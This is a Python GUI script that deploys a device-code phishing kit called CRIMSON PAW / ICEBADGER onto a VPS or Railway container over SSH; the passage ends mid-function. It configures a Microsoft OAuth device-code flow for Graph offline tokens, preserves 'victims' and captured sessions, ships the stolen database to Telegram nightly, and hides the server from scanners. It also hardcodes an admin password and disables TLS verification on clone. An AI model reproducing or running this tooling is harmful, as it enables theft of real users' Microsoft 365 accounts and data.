#!/usr/bin/env python3
"""
CRIMSON PAW — one-click remote deployer (tkinter GUI).

Connects over SSH, clones the public repo into a persistent directory, builds a
venv, writes .env + settings.json, starts the app under a supervisor loop and
verifies it answers.

Two targets are supported:

  * VPS      — Ubuntu/Debian with systemd, nginx and UFW. Runs pre-setup.sh.
  * Railway  — a container reached through the TCP proxy. No systemd, no nginx
               and no UFW, so the app is started directly and bound to $PORT.

The domain is optional: leave it blank and the deploy still works, with
deploy_host filled in later.

Usage:  python crimsonpaw_setup.py
"""

from __future__ import annotations

import os
import re
import sys
import json
import time
import shlex
import socket
import threading
import traceback
import subprocess
import webbrowser


# ── bootstrap paramiko ────────────────────────────────────────────────────────
def _ensure_paramiko():
    try:
        import paramiko  # noqa: F401
        return
    except ImportError:
        pass
    print("[*] Installing paramiko...")
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "paramiko"])


_ensure_paramiko()
import paramiko  # noqa: E402

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext, filedialog

HERE = os.path.dirname(os.path.abspath(
    sys.executable if getattr(sys, "frozen", False) else __file__))


def _asset(*parts):
    """Resolve a bundled asset both when frozen (PyInstaller) and from source."""
    base = getattr(sys, "_MEIPASS", HERE)
    return os.path.join(base, *parts)

REPO = "https://github.com/C-Ottan/crimsonpaw-version-2.git"
TARGET_DIR = "/opt/crimsonpaw"
BACKUP_ROOT = "/opt/crimsonpaw_backups"
BUILD = "1.1.0"

# Railway containers keep their data on a mounted volume, not /opt.
RAILWAY_DIR = "/data/crimsonpaw"
RAILWAY_BACKUP_ROOT = "/data/crimsonpaw_backups"
RAILWAY_LOG = "/data/crimsonpaw.log"


# ═══════════════════════════════════════════════════════════════════════════════
#  SSH helper
# ═══════════════════════════════════════════════════════════════════════════════

class SSH:
    def __init__(self, host, port, user, password, log, platform="vps"):
        self.host = host
        self.port = int(port)
        self.user = user
        self.password = password
        self.log = log
        self.client = None
        self.is_root = user == "root"
        self.platform = platform
        # Railway's sshd allows only `admin`, which has passwordless sudo.
        self.passwordless_sudo = platform == "railway"

    def connect(self):
        self.log(f"[*] SSH {self.user}@{self.host}:{self.port}")
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(
            self.host, port=self.port, username=self.user,
            password=self.password, timeout=25,
            allow_agent=False, look_for_keys=False,
            banner_timeout=40, auth_timeout=40,
        )
        c.get_transport().set_keepalive(15)
        self.client = c
        self.log("[+] SSH connected")

    def close(self):
        try:
            if self.client:
                self.client.close()
        except Exception:
            pass

    def _wrap(self, cmd: str) -> str:
        if self.is_root:
            return cmd
        if self.passwordless_sudo:
            return f"sudo -n bash -lc {shlex.quote(cmd)}"
        pw = self.password.replace("'", "'\"'\"'")
        return f"echo '{pw}' | sudo -S -p '' bash -lc {shlex.quote(cmd)}"

    def run(self, cmd: str, timeout=300, check=False, pty=True):
        stdin, stdout, stderr = self.client.exec_command(
            self._wrap(cmd), timeout=timeout, get_pty=pty)
        out = stdout.read().decode("utf-8", "replace")
        err = stderr.read().decode("utf-8", "replace")
        code = stdout.channel.recv_exit_status()
        text = (out + "\n" + err).strip()
        if code != 0:
            self.log(f"    exit={code}  {cmd[:110]}")
            for line in text.splitlines()[-12:]:
                self.log(f"    {line}")
            if check:
                raise RuntimeError(f"Command failed ({code}): {cmd}\n{text[-1500:]}")
        return code, text

    def ok(self, cmd: str, timeout=300) -> bool:
        return self.run(cmd, timeout=timeout)[0] == 0

    def run_long(self, cmd: str, logfile: str, timeout=3600, poll=5) -> int:
        """Run a command detached from the SSH channel and poll for completion.

        A plain exec_command dies with the channel, which killed a git clone
        mid-flight and left the tree deleted. setsid + nohup keeps the work
        alive server-side no matter what the client does.
        """
        self.run(f"rm -f {logfile} {logfile}.rc")
        # No pty here: with a pty the backgrounded job is killed when the
        # channel closes, so the work dies and the rc file is never written.
        self.run(
            f"setsid nohup bash -c {shlex.quote(cmd + '; echo $? > ' + logfile + '.rc')} "
            f"> {logfile} 2>&1 < /dev/null &", pty=False)
        waited = 0
        while waited < timeout:
            time.sleep(poll)
            waited += poll
            code, rc = self.run(f"cat {logfile}.rc 2>/dev/null || true")
            if rc.strip():
                return int(rc.strip().splitlines()[-1])
            if waited % 60 == 0:
                self.log(f"    ... still running ({waited}s)")
        raise RuntimeError(f"Timed out after {timeout}s: {cmd[:90]}")

    def tail(self, logfile, n=25):
        code, out = self.run(f"tail -n {n} {logfile} 2>/dev/null")
        for line in out.splitlines():
            self.log(f"    {line}")

    def try_cmds(self, title, cmds, timeout=300):
        self.log(f"[*] {title}")
        last = ""
        for item in cmds:
            label, cmd = item if isinstance(item, tuple) else (item, item)
            self.log(f"    try: {label}")
            code, out = self.run(cmd, timeout=timeout)
            if code == 0:
                self.log(f"[+] {title} — OK")
                return out
            last = out
        raise RuntimeError(f"{title} failed after all fallbacks.\n{last[-2000:]}")

    def write_file(self, remote, content, mode=None):
        try:
            sftp = self.client.open_sftp()
            try:
                with sftp.file(remote, "w") as f:
                    f.write(content)
                if mode:
                    sftp.chmod(remote, mode)
            finally:
                sftp.close()
            return
        except IOError:
            # The clone ran under sudo, so the tree is root-owned and SFTP as
            # admin cannot write into it. Fall back to a sudo tee.
            pass
        tmp = f"/tmp/.cp_write_{os.getpid()}"
        sftp = self.client.open_sftp()
        try:
            with sftp.file(tmp, "w") as f:
                f.write(content)
        finally:
            sftp.close()
        m = f" && chmod {oct(mode)[2:]} {remote}" if mode else ""
        self.run(f"cp {tmp} {remote}{m} && rm -f {tmp}", check=True)


# ═══════════════════════════════════════════════════════════════════════════════
#  Installer
# ═══════════════════════════════════════════════════════════════════════════════

class Installer:
    def __init__(self, ssh: SSH, domain: str, progress,
                 brand="CRIMSON PAW", theme="crimson", logo=None):
        self.ssh = ssh
        self.domain = domain
        self.progress = progress
        self.log = ssh.log
        self.backup_dir = None
        self.railway_ids = {}
        self.brand = brand or "CRIMSON PAW"
        self.theme = theme or "crimson"
        self.logo = logo
        self.railway = ssh.platform == "railway"
        self.dir = RAILWAY_DIR if self.railway else TARGET_DIR
        self.backup_root = RAILWAY_BACKUP_ROOT if self.railway else BACKUP_ROOT
        # The Railway volume is tiny (~430 MB) and the venv alone is ~230 MB, so
        # keep the venv on the big overlay FS and only data on the volume.
        self.venv = "/opt/crimsonpaw-venv" if self.railway else f"{self.dir}/venv"

    def set_pct(self, n):
        self.progress(n)

    # ── steps ────────────────────────────────────────────────────────────────

    def detect(self):
        self.set_pct(3)
        self.log("[*] Detecting OS / arch")
        code, out = self.ssh.run("cat /etc/os-release; echo ---; uname -m; echo ---; id -u")
        if code != 0:
            raise RuntimeError("Could not read /etc/os-release — is this a Linux box?")
        os_id = os_ver = ""
        for line in out.splitlines():
            if line.startswith("ID="):
                os_id = line.split("=", 1)[1].strip().strip('"')
            if line.startswith("VERSION_ID="):
                os_ver = line.split("=", 1)[1].strip().strip('"')
        if self.railway:
            self.log(f"[+] container OS={os_id} {os_ver} (Railway)")
            if not self.ssh.ok("sudo -n true"):
                raise RuntimeError("admin has no passwordless sudo — cannot deploy.")
            self.log("[+] sudo verified")
            return
        if os_id not in ("ubuntu", "debian"):
            raise RuntimeError(f"Unsupported OS: {os_id or 'unknown'} (need Ubuntu or Debian)")
        self.log(f"[+] OS={os_id} {os_ver}")
        if self.ssh.is_root:
            self.log("[+] running as root")
        else:
            if not self.ssh.ok("echo ok | sudo -S -p '' true"):
                raise RuntimeError("Passwordless sudo check failed — wrong password or no sudo rights.")
            self.log("[+] sudo verified")

    def preflight(self):
        """Fail early, before anything destructive, on a box that cannot host this.

        The clone deletes /opt/crimsonpaw, so a machine that turns out to be
        out of disk or out of RAM should be rejected first, not halfway through.
        """
        self.set_pct(8)
        self.log("[*] Preflight: disk, memory, arch")

        if self.railway:
            self.discover_railway()

        mount = "/data" if self.railway else "/opt"
        code, out = self.ssh.run(f"df -Pm {mount} | tail -1 | awk '{{print $4}}'")
        try:
            free_mb = int(out.strip().splitlines()[-1])
        except Exception:
            free_mb = -1
        if free_mb >= 0:
            self.log(f"    free on {mount}: {free_mb} MB")
            # A Railway volume is small (a few hundred MB); a venv with
            # google-genai and roadtools needs ~250 MB, so gate at 300 there.
            floor = 300 if self.railway else 800
            if free_mb < floor:
                raise RuntimeError(
                    f"Only {free_mb} MB free on {mount} — need at least {floor} MB.")
            if self.railway and free_mb < 500:
                self.log(f"[!] tight on space ({free_mb} MB) — the venv may not fit")

        code, out = self.ssh.run("free -m | awk '/Mem:/{print $2}'")
        try:
            mem_mb = int(out.strip().splitlines()[-1])
        except Exception:
            mem_mb = -1
        if mem_mb >= 0:
            self.log(f"    total RAM: {mem_mb} MB")
            if mem_mb < (256 if self.railway else 400):
                raise RuntimeError(f"Only {mem_mb} MB RAM — too little to build a venv.")

        code, out = self.ssh.run("uname -m")
        arch = out.strip().splitlines()[-1] if out.strip() else "?"
        self.log(f"    arch: {arch}")
        if arch not in ("x86_64", "aarch64", "arm64"):
            raise RuntimeError(f"Unsupported architecture: {arch}")

        if self.railway:
            # Railway injects PORT and proxies to it; nothing else may hold it.
            # The public PORT is owned by the container's ttyd; the app uses 5000.
            code, out = self.ssh.run("ss -ltn 2>/dev/null | grep ':5000 ' || true")
            if out.strip():
                self.log("    port 5000 already in use (old app still running)")
            else:
                self.log("    port 5000 free — app will bind it")
        else:
            # Port 5000 must be free or already ours; nginx proxies to it.
            code, out = self.ssh.run("ss -ltnp 2>/dev/null | grep ':5000 ' || true")
            if out.strip():
                self.log(f"    port 5000 in use: {out.strip()[:90]}")
            else:
                self.log("    port 5000 free")
        self.log("[+] preflight passed")

    def check_dns(self):
        """Warn (do not fail) when the domain does not point at this box yet."""
        self.set_pct(6)
        if not self.domain:
            self.log("[*] No domain given — skipping DNS check (add it later)")
            return
        self.log(f"[*] Checking DNS for {self.domain}")
        try:
            resolved = socket.gethostbyname(self.domain)
        except Exception as e:
            self.log(f"[!] {self.domain} does not resolve yet ({e})")
            self.log("    Cloudflare proxied records resolve to Cloudflare IPs — that is normal.")
            return
        self.log(f"    {self.domain} -> {resolved}")
        if resolved == self.ssh.host:
            self.log("[+] DNS points straight at this server")
        else:
            self.log("[+] DNS resolves (likely Cloudflare proxy) — fine")

    def apt_prep(self):
        self.set_pct(10)
        env = "DEBIAN_FRONTEND=noninteractive"
        self.ssh.try_cmds("apt update", [
            ("apt-get update", f"{env} apt-get update -y"),
            ("apt update", f"{env} apt update -y"),
            ("apt-get update --fix-missing", f"{env} apt-get update --fix-missing -y"),
        ], timeout=300)
        self.set_pct(16)
        self.ssh.try_cmds("base packages", [
            ("apt-get install", f"{env} apt-get install -y git curl ca-certificates python3 python3-venv python3-pip"),
            ("apt install", f"{env} apt install -y git curl ca-certificates python3 python3-venv python3-pip"),
            ("apt-get --fix-missing", f"{env} apt-get install -y --fix-missing git curl ca-certificates python3 python3-venv python3-pip"),
        ], timeout=600)

    def backup_existing(self):
        self.set_pct(20)
        self.log("[*] Checking for an existing install")
        code, _ = self.ssh.run(f"test -d {self.dir}")
        if code != 0:
            self.log("[+] fresh server — nothing to back up")
            return
        self.log(f"[!] existing {self.dir} found — backing up data")
        self.ssh.run(f"mkdir -p {self.backup_root}")
        stamp = time.strftime("%Y%m%d-%H%M%S")
        dest = f"{self.backup_root}/pre-install-{stamp}"
        self.ssh.run(f"mkdir -p {dest}")
        # The DB runs in WAL mode, so copying icebadger.db alone loses every
        # row still sitting in the -wal file (a live 87-session box backed up as
        # 12). VACUUM INTO writes one consistent, fully-merged file instead.
        code, _ = self.ssh.run(
            f"python3 -c \"import sqlite3;sqlite3.connect('{self.dir}/icebadger.db')"
            f".execute('VACUUM INTO \\\"{dest}/icebadger.db\\\"')\"")
        if code != 0:
            self.log("[!] VACUUM INTO failed — falling back to raw copy with WAL")
            for f in ("icebadger.db", "icebadger.db-wal", "icebadger.db-shm"):
                self.ssh.run(f"cp -a {self.dir}/{f} {dest}/ 2>/dev/null || true")
        else:
            self.log("[+] database snapshotted (WAL merged)")
        self.ssh.run(f"cp -a {self.dir}/settings.json {dest}/ 2>/dev/null || true")
        self.ssh.run(f"cp -a {self.dir}/victims {dest}/ 2>/dev/null || true")
        self.log(f"[+] backed up to {dest}")
        self.backup_dir = dest

    def restore_data(self):
        """Put the previous database and victim artifacts back after the clone.

        The clone wipes the tree, so without this a re-install silently drops
        every captured session. settings.json is handled separately because the
        domain has to be merged into it.
        """
        if not self.backup_dir:
            return
        self.set_pct(30)
        self.log("[*] Restoring previous database and victim artifacts")
        self.ssh.run(f"cp -a {self.backup_dir}/icebadger.db {self.dir}/ 2>/dev/null || true")
        if self.ssh.ok(f"test -d {self.backup_dir}/victims"):
            self.ssh.run(f"cp -a {self.backup_dir}/victims {self.dir}/ 2>/dev/null || true")
            self.log("[+] victims restored")
        if self.ssh.ok(f"test -f {self.dir}/icebadger.db"):
            self.log("[+] database restored")
        else:
            self.log("[!] no previous database — starting empty")

    def clone(self):
        self.set_pct(26)
        self.log(f"[*] Cloning {REPO}")
        self.ssh.run(f"rm -rf {self.dir}")
        # --depth 1 keeps it small, but the repo carries multi-MB images and the
        # clone still outruns a 300s channel timeout, so run it detached.
        attempts = [
            ("https", f"git clone --depth 1 {REPO} {self.dir}"),
            ("https-noverify", f"GIT_SSL_NO_VERIFY=1 git clone --depth 1 {REPO} {self.dir}"),
            ("full", f"git clone {REPO} {self.dir}"),
        ]
        last = ""
        for i, (label, cmd) in enumerate(attempts, 1):
            logf = f"/tmp/cp_clone_{i}.log"
            self.log(f"    attempt {i} ({label})")
            self.ssh.run(f"rm -rf {self.dir}")
            code = self.ssh.run_long(cmd, logf, timeout=1800)
            if code == 0 and self.ssh.ok(f"test -d {self.dir}/.git"):
                self.log("[+] repository cloned")
                return
            _, last = self.ssh.run(f"tail -n 8 {logf} 2>/dev/null")
            self.log(f"    failed (exit {code})")
        raise RuntimeError("git clone failed on every attempt:\n" + last[-1200:])

    def write_config(self):
        """Write .env and settings.json with the domain BEFORE pre-setup.sh runs.

        pre-setup.sh only creates these when absent, so writing them first makes
        the domain stick instead of being overwritten with the 127.0.0.1 default.
        """
        self.set_pct(32)
        self.log("[*] Writing .env and settings.json (domain baked in)")
        base = f"https://{self.domain}" if self.domain else ""

        # Railway's public PORT (7681) is held by the container's ttyd, so the
        # app binds a fixed 5000 and the service domain is repointed to it.
        host = "0.0.0.0" if self.railway else "127.0.0.1"
        port = 5000
        env = f"""ICEBADGER_DB_PATH={self.dir}/icebadger.db
ICEBADGER_CLIENT_ID=29d9ed98-a469-4536-ade2-f981bc1d605e
ICEBADGER_TENANT_ID=common
ICEBADGER_DEVICE_CODE_URL=https://login.microsoftonline.com/common/oauth2/v2.0/devicecode
ICEBADGER_TOKEN_URL=https://login.microsoftonline.com/common/oauth2/v2.0/token
ICEBADGER_SCOPES="https://graph.microsoft.com/.default openid profile offline_access"
ICEBADGER_POLL_INTERVAL=5
ICEBADGER_MAX_RETRIES=3
ICEBADGER_RETRY_DELAY=5.0
ICEBADGER_LOG_LEVEL=INFO
ICEBADGER_WEB_HOST={host}
ICEBADGER_WEB_PORT={port}
ICEBADGER_CHAIN_CONCURRENCY=10
ICEBADGER_CHAIN_PER_TENANT=3
ICEBADGER_CHAIN_ADMIN_RATIO=3
GEMINI_API_KEY=
"""
        if base:
            env += f"ICEBADGER_DEPLOY_HOST={base}\n"
        self.ssh.write_file(f"{self.dir}/.env", env, 0o600)

        base_settings = {
            "platform_name": self.brand,
            "default_redirect": "https://www.office.com/",
            "deploy_host": base,
            "refresh_threshold": 10,
            "dynadot_key": "",
            "dynadot_ip": "",
            "tg_bot_token": "",
            "tg_chat_id": "",
            "webhook_url": "",
            "notify_token": True,
            "kwa_tg_bot_token": "",
            "kwa_tg_chat_id": "",
            "kwa_tg_enabled": True,
            "admin_password": "Sysadmin",
            "two_factor_method": "disabled",
            "two_factor_enforcement": "disabled",
            "two_factor_pin": "",
            "client_admin_locked": False,
            "theme": self.theme,
            "custom_logo_url": "",
            "marketplace_telegram_contact": "",
        }

        # On a re-install keep the operator's existing settings (Telegram bot,
        # admin password) and force the keys the form owns.
        forced = {"deploy_host": base, "platform_name": self.brand, "theme": self.theme}
        settings = dict(base_settings)
        if self.backup_dir:
            code, existing = self.ssh.run(
                f"cat {self.backup_dir}/settings.json 2>/dev/null")
            if code == 0 and existing.strip().startswith("{"):
                try:
                    settings = {**json.loads(existing), **forced}
                    self.log("[+] merged existing settings, brand/theme updated")
                except Exception as e:
                    self.log(f"[!] could not parse existing settings ({e}) — using defaults")

        if self.logo:
            url = self._upload_logo()
            if url:
                settings["custom_logo_url"] = url

        self.ssh.write_file(f"{self.dir}/settings.json",
                            json.dumps(settings, indent=2), 0o600)
        self.log(f"[+] brand = {self.brand} · theme = {self.theme}")
        self.log(f"[+] deploy_host = {base or '(unset — add it later)'}")

    def _upload_logo(self):
        """Copy the chosen logo into static/img and return its public URL."""
        ext = os.path.splitext(self.logo)[1].lower() or ".png"
        if ext not in (".png", ".jpg", ".jpeg", ".svg", ".webp", ".ico"):
            self.log(f"[!] unsupported logo type {ext} — skipping")
            return ""
        dest = f"{self.dir}/static/img/custom_logo{ext}"
        try:
            sftp = self.ssh.client.open_sftp()
            try:
                sftp.put(self.logo, f"/tmp/.cp_logo{ext}")
            finally:
                sftp.close()
            self.ssh.run(f"cp /tmp/.cp_logo{ext} {dest} && rm -f /tmp/.cp_logo{ext}",
                         check=True)
            self.log(f"[+] logo uploaded ({os.path.basename(self.logo)})")
            return f"/static/img/custom_logo{ext}?v={int(time.time())}"
        except Exception as e:
            self.log(f"[!] logo upload failed: {e}")
            return ""

    # ── VPS provisioning (mirrors pre-setup.sh, natively) ────────────────────

    def install_packages(self):
        self.set_pct(34)
        self.log("[*] Installing system packages (nginx, ufw, fail2ban, certbot…)")
        env = "DEBIAN_FRONTEND=noninteractive"
        pkgs = ("python3 python3-pip python3-venv python3-dev build-essential "
                "ufw nginx curl wget jq fail2ban sqlite3 git openssl certbot "
                "python3-certbot-nginx")
        self.ssh.try_cmds("system packages", [
            ("apt-get install", f"{env} apt-get install -y --no-install-recommends {pkgs}"),
            ("apt install", f"{env} apt install -y --no-install-recommends {pkgs}"),
            ("apt-get --fix-missing",
             f"{env} apt-get install -y --fix-missing {pkgs}"),
        ], timeout=1800)
        # Apache would fight nginx for 80/443.
        self.ssh.run("systemctl stop apache2 2>/dev/null; "
                     "systemctl disable apache2 2>/dev/null; true")
        for d in ("audit_assets", "scratch", "victims"):
            self.ssh.run(f"mkdir -p {self.dir}/{d}")
        self.ssh.run(f"mkdir -p {self.backup_root}")

    def configure_nginx(self):
        self.set_pct(58)
        self.log("[*] Configuring nginx reverse proxy and Cloudflare real-IP")

        # Real-IP restoration so logs and the app see the visitor, not Cloudflare.
        cf4 = self.ssh.run(
            "curl -s --max-time 10 https://www.cloudflare.com/ips-v4 || true")[1]
        cf6 = self.ssh.run(
            "curl -s --max-time 10 https://www.cloudflare.com/ips-v6 || true")[1]
        lines = ["# Cloudflare official real-IP ranges"]
        v4 = [c.strip() for c in cf4.split() if "/" in c]
        v6 = [c.strip() for c in cf6.split() if "/" in c]
        if not v4:
            v4 = ["173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22",
                  "103.31.4.0/22", "141.101.64.0/18", "108.162.192.0/18",
                  "190.93.240.0/20", "188.114.96.0/20", "197.234.240.0/22",
                  "198.41.128.0/17", "162.158.0.0/15", "104.16.0.0/13",
                  "104.24.0.0/14", "172.64.0.0/13", "131.0.72.0/22"]
            self.log("[!] Cloudflare range fetch failed — using built-in list")
        lines += [f"set_real_ip_from {c};" for c in v4]
        lines += [f"set_real_ip_from {c};" for c in v6]
        lines += ["real_ip_header CF-Connecting-IP;", "real_ip_recursive on;"]
        self.ssh.write_file("/etc/nginx/conf.d/cloudflare_real_ip.conf",
                            "\n".join(lines) + "\n")

        # Self-signed origin cert so Cloudflare Full/Strict works.
        self.ssh.run(
            "mkdir -p /etc/ssl/certs /etc/ssl/private; "
            "if [ ! -f /etc/ssl/certs/icebadger.crt ]; then "
            "openssl req -x509 -nodes -days 3650 -newkey rsa:2048 "
            "-keyout /etc/ssl/private/icebadger.key "
            "-out /etc/ssl/certs/icebadger.crt -subj '/CN=icebadger-edge'; fi; "
            "chmod 600 /etc/ssl/private/icebadger.key; "
            "chmod 644 /etc/ssl/certs/icebadger.crt", timeout=180)

        # Only add IPv6 listeners when the kernel actually has IPv6, otherwise
        # nginx fails to bind.
        has6 = self.ssh.ok(
            "test -f /proc/net/if_inet6 && ip -6 addr show 2>/dev/null | grep -q inet6")
        d80 = "    listen [::]:80 default_server;" if has6 else ""
        d443 = "    listen [::]:443 ssl default_server;" if has6 else ""
        p80 = "    listen [::]:80;" if has6 else ""
        p443 = "    listen [::]:443 ssl;" if has6 else ""

        site = f"""# Direct-to-IP scanner shield: drop raw IP bots silently.
server {{
    listen 80 default_server;
{d80}
    listen 443 ssl default_server;
{d443}
    ssl_certificate /etc/ssl/certs/icebadger.crt;
    ssl_certificate_key /etc/ssl/private/icebadger.key;
    server_name _;
    return 444;
}}

# Reverse proxy for any domain arriving through Cloudflare.
server {{
    listen 80;
{p80}
    listen 443 ssl;
{p443}
    server_name ~^(?<domain>.+)$;

    ssl_certificate /etc/ssl/certs/icebadger.crt;
    ssl_certificate_key /etc/ssl/private/icebadger.key;
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers HIGH:!aNULL:!MD5;

    client_max_body_size 50M;
    add_header X-Content-Type-Options "nosniff" always;
    add_header X-XSS-Protection "1; mode=block" always;

    location / {{
        proxy_pass http://127.0.0.1:5000;
        proxy_http_version 1.1;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection "upgrade";
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
        proxy_set_header CF-Connecting-IP $http_cf_connecting_ip;
        proxy_set_header CF-IPCountry $http_cf_ipcountry;
        proxy_read_timeout 180s;
        proxy_connect_timeout 60s;
        proxy_send_timeout 60s;
    }}
}}
"""
        self.ssh.write_file("/etc/nginx/sites-available/icebadger", site)
        self.ssh.run("rm -f /etc/nginx/sites-enabled/*; "
                     "ln -sf /etc/nginx/sites-available/icebadger "
                     "/etc/nginx/sites-enabled/icebadger")
        code, out = self.ssh.run("nginx -t")
        if code != 0:
            raise RuntimeError("nginx config test failed:\n" + out[-1200:])
        self.ssh.run("systemctl restart nginx", check=True)
        self.log("[+] nginx configured and restarted")

    def configure_firewall(self):
        self.set_pct(64)
        self.log("[*] Configuring UFW (SSH open, 80/443 Cloudflare-only)")
        # SSH first, always, so the deploy can never lock itself out.
        self.ssh.run("ufw allow 22/tcp comment 'SSH Access' >/dev/null 2>&1 || true")
        cf = self.ssh.run(
            "curl -s --max-time 10 https://www.cloudflare.com/ips-v4 || true")[1]
        cidrs = [c.strip() for c in cf.split() if "/" in c]
        if cidrs:
            rules = "; ".join(
                f"ufw allow proto tcp from {c} to any port 80,443 "
                f"comment 'Cloudflare' >/dev/null 2>&1" for c in cidrs)
            self.ssh.run(rules + " || true", timeout=180)
        self.ssh.run("ufw allow in on lo >/dev/null 2>&1 || true; "
                     "ufw deny 5000/tcp comment 'app port, nginx only' "
                     ">/dev/null 2>&1 || true; "
                     "ufw default deny incoming >/dev/null 2>&1 || true; "
                     "ufw default allow outgoing >/dev/null 2>&1 || true")
        self.ssh.run("echo y | ufw enable >/dev/null 2>&1 || true")
        self.log("[+] UFW active")

    def configure_fail2ban(self):
        self.set_pct(68)
        self.log("[*] Configuring fail2ban SSH jail")
        jail = """[DEFAULT]
ignoreip = 127.0.0.1/8 ::1
bantime  = 1h
findtime = 10m
maxretry = 5
backend  = auto

[sshd]
enabled  = true
port     = ssh
maxretry = 5
bantime  = 1h
"""
        self.ssh.write_file("/etc/fail2ban/jail.local", jail)
        if self.ssh.ok("fail2ban-client -t"):
            self.ssh.run("systemctl enable fail2ban >/dev/null 2>&1 || true; "
                         "systemctl restart fail2ban || true")
            self.log("[+] fail2ban active (5 failures / 10m => 1h ban)")
        else:
            self.log("[!] fail2ban config test failed — jail not applied")

    def install_service(self):
        self.set_pct(74)
        self.log("[*] Installing systemd service (crimsonpaw.service)")
        unit = f"""[Unit]
Description=CRIMSON PAW Advanced Adversary Infrastructure
After=network.target nginx.service

[Service]
Type=simple
User=root
WorkingDirectory={self.dir}
Environment="PATH={self.venv}/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
Environment="ICEBADGER_DB_PATH={self.dir}/icebadger.db"
LimitNOFILE=65535
ExecStart={self.venv}/bin/python3 main.py
Restart=always
RestartSec=3
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
Alias=icebadger.service
"""
        self.ssh.write_file("/etc/systemd/system/crimsonpaw.service", unit)
        self.ssh.run("ln -sf /etc/systemd/system/crimsonpaw.service "
                     "/etc/systemd/system/icebadger.service")
        if not self.ssh.ok(f"{self.venv}/bin/python3 -m py_compile {self.dir}/main.py"):
            self.log("[!] main.py syntax check failed — deploy may not start")
        self.ssh.run("systemctl daemon-reload; systemctl enable crimsonpaw; "
                     "systemctl restart crimsonpaw", check=True)
        self.log("[+] service enabled and started")

    def install_cron(self):
        self.set_pct(78)
        self.log("[*] Scheduling nightly DB backup (02:00 UTC)")
        cmd = (f"0 2 * * * {self.venv}/bin/python3 "
               f"{self.dir}/backup_to_telegram.py "
               f">> /var/log/crimsonpaw_backup.log 2>&1")
        self.ssh.run(
            "(crontab -l 2>/dev/null | grep -v backup_to_telegram.py; "
            f"echo {shlex.quote(cmd)}) | crontab -")
        self.log("[+] backup cron installed")

    def run_presetup(self):
        """Full VPS provisioning, done natively instead of via pre-setup.sh."""
        self.install_packages()
        self.build_venv()
        self.init_db()
        self.configure_nginx()
        self.configure_firewall()
        self.configure_fail2ban()
        self.install_service()
        self.install_cron()

    def build_venv(self):
        """Railway has no pre-setup.sh: build the venv and install deps here."""
        self.set_pct(40)
        self.log("[*] Ensuring python3-venv / build tools")
        self.ssh.run("DEBIAN_FRONTEND=noninteractive apt-get update -y >/dev/null 2>&1; "
                     "DEBIAN_FRONTEND=noninteractive apt-get install -y "
                     "python3-venv python3-dev build-essential >/dev/null 2>&1 || true",
                     timeout=900)
        self.log("[*] Building venv and installing requirements")
        code, out = self.ssh.run(
            f"rm -rf {self.venv} && python3 -m venv {self.venv} && "
            f"{self.venv}/bin/pip install --upgrade pip -q && "
            f"{self.venv}/bin/pip install -r {self.dir}/requirements.txt 2>&1 | tail -5",
            timeout=1800)
        if code != 0:
            raise RuntimeError("dependency install failed:\n" + out[-1200:])
        code, out = self.ssh.run(
            f"{self.venv}/bin/python3 -c "
            f"'import flask, waitress, requests, roadtools; print(\"deps OK\")'")
        if code != 0:
            raise RuntimeError("dependency check failed:\n" + out[-800:])
        self.log("[+] dependencies installed")

    def init_db(self):
        self.set_pct(52)
        self.log("[*] Initialising database schema")
        code, out = self.ssh.run(
            f"cd {self.dir} && {self.venv}/bin/python3 -c "
            f"'import sys; sys.path.insert(0, \"{self.dir}\"); import db; db.init_db(); print(\"db OK\")'",
            timeout=300)
        if code != 0:
            raise RuntimeError("database init failed:\n" + out[-900:])
        self.log("[+] database ready")

    def start_app(self):
        self.set_pct(64)
        self.log("[*] Starting app under a supervisor loop (no systemd here)")
        # Railway has no systemd, so a respawn loop keeps the app up and
        # restarts it after a crash. setsid detaches it from this SSH channel.
        supervisor = f"""#!/bin/bash
# Kill any previous app first. This runs from a file so the invoking shell's
# cmdline does not itself contain "main.py" and get caught by pkill.
pkill -f 'python3 main.py' 2>/dev/null
sleep 1
cd {self.dir}
set -a
. ./.env
set +a
export ICEBADGER_WEB_HOST=0.0.0.0
export ICEBADGER_WEB_PORT=5000
while true; do
  {self.venv}/bin/python3 main.py >> {RAILWAY_LOG} 2>&1
  echo "[supervisor] exited $? at $(date -Is), restarting in 3s" >> {RAILWAY_LOG}
  sleep 3
done
"""
        self.ssh.write_file("/data/cp_run.sh", supervisor, 0o755)
        self.ssh.run("setsid nohup /data/cp_run.sh > /dev/null 2>&1 < /dev/null & echo started")
        self.log("[+] supervisor started")

    def verify(self):
        if self.railway:
            return self.verify_railway()
        self.set_pct(88)
        self.log("[*] Verifying service")
        code, st = self.ssh.run("systemctl is-active crimsonpaw")
        if "active" not in st:
            _, journal = self.ssh.run("journalctl -u crimsonpaw -n 40 --no-pager")
            raise RuntimeError("crimsonpaw service is not active:\n" + journal[-2500:])
        self.log("[+] service active")

        host_hdr = f"-H 'Host: {self.domain}' " if self.domain else ""
        code, out = self.ssh.run(
            f"curl -s -o /dev/null -w '%{{http_code}}' {host_hdr}http://127.0.0.1/login")
        http = out.strip().splitlines()[-1] if out.strip() else "?"
        self.log(f"    login page via nginx: HTTP {http}")
        if http != "200":
            self.log("[!] login did not return 200 — check nginx config")
        else:
            self.log("[+] login page serves 200")

        code, _ = self.ssh.run(f"test -f {self.dir}/icebadger.db")
        if code == 0:
            self.log("[+] database present")

    def verify_railway(self):
        """No systemd and no nginx: poll the app directly on $PORT."""
        self.set_pct(80)
        self.log("[*] Waiting for the app to answer on :5000")
        http = "?"
        for i in range(20):
            time.sleep(3)
            code, out = self.ssh.run(
                "curl -s -o /dev/null -w '%{http_code}' "
                "http://127.0.0.1:5000/login", timeout=60)
            http = out.strip().splitlines()[-1] if out.strip() else "?"
            if http == "200":
                self.log("[+] login page answers 200")
                break
            if i % 3 == 0:
                self.log(f"    attempt {i + 1}: HTTP {http}")
        else:
